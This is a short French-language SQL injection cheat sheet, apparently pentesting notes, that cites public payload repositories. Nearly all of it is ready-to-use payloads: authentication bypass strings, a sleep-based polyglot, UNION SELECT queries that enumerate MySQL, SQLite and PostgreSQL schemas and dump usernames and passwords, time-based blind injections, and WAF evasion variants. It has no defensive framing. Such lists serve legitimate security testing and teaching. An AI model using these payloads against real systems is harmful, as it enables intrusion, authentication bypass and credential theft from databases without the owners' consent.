# SQL Injection (SQLi) — Vecteurs Essentiels

> Références complètes : [PayloadsAllTheThings - SQLi](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection) · [HackTricks - SQLi](https://book.hacktricks.xyz/pentesting-web/sql-injection)

## 1. Détection & Auth Bypass
```sql
'
"
' OR '1'='1
' OR 1=1-- -
" OR 1=1-- -
admin'-- -
admin' #
') OR ('1'='1'-- -
```

## 2. Polyglotte rapide
```sql
SLEEP(5) /*' or SLEEP(5) or '" or SLEEP(5) or "*/
```

## 3. UNION SELECT (Enumeration)
```sql
-- Trouver le nombre de colonnes
' ORDER BY 1-- -
' ORDER BY 5-- -
' UNION SELECT NULL,NULL,NULL-- -

-- MySQL / MariaDB : version, user, db, tables
' UNION SELECT 1,version(),user(),database()-- -
' UNION SELECT 1,group_concat(table_name),3,4 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,group_concat(column_name),3,4 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,group_concat(username,':',password),3,4 FROM users-- -

-- SQLite
' UNION SELECT 1,sql,3 FROM sqlite_master WHERE type='table'-- -

-- PostgreSQL
' UNION SELECT 1,version(),current_user,current_database()-- -
' UNION SELECT 1,string_agg(table_name,','),3,4 FROM information_schema.tables WHERE table_schema='public'-- -
```

## 4. Time-Based Blind
```sql
-- MySQL
' AND SLEEP(5)-- -
' OR IF(1=1,SLEEP(5),0)-- -

-- PostgreSQL
'; SELECT pg_sleep(5)-- -

-- SQLite (heavy query)
' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(100000000/2))))-- -
```

## 5. Bypasses WAF courants
```sql
-- Espaces remplacés par commentaires ou sauts de ligne
'/**/OR/**/1=1--+-
'%0aOR%0a1=1--+-

-- Casse alternée / double mot-clé
' uNiOn sElEcT 1,2,3-- -
' UNunionION SEselectLECT 1,2,3-- -
```
